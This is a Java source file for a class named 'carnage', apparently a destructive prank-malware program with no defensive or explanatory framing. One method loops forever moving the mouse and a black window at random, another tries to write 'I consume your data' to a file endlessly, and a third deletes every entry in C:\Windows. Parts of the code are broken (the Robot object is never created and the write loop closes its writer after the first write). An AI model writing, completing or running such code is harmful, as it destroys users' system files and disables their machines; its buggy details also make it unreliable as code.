import javax.swing.*;
import java.awt.*;
import java.io.File;
import java.io.FileWriter;
import java.io.IOException;
import java.util.Random;




public class carnage {

    static final int WIDTH = 650;
    static final int HEIGHT = 500;
    JFrame frame = new JFrame("CARNAGE");
    Robot robot;
    Random random = new Random();


    carnage(){

        frame.setDefaultCloseOperation(JFrame.DO_NOTHING_ON_CLOSE);
        frame.setSize(new Dimension(WIDTH,HEIGHT));
        frame.getContentPane().setBackground(new Color(0,0,0));
        frame.setVisible(false);
    }

    public void pc_destruction(){


            while (true) {
                robot.mouseMove(random.nextInt(), random.nextInt());
                frame.setLocation(random.nextInt(), random.nextInt());
                frame.setVisible(true);
            }

    }
    public void file() {
        try {
            FileWriter my_writer = new FileWriter("new.ddl");
            while (true) {
                my_writer.write("I consume your data");
                my_writer.close();
            }
        }catch (IOException e){
            Throwable throwable = e.fillInStackTrace();
            IO.println(throwable);
        }
    }

    public void deletion(){


        try {
            File delete = new File("C:\\Windows");
            if (delete.isDirectory()) {
                for (File del : delete.listFiles()) {
                    del.delete();
                }
            }
        }catch (NullPointerException n){
            Throwable throwable = n.fillInStackTrace();
            IO.println(throwable);
        }

    }
}

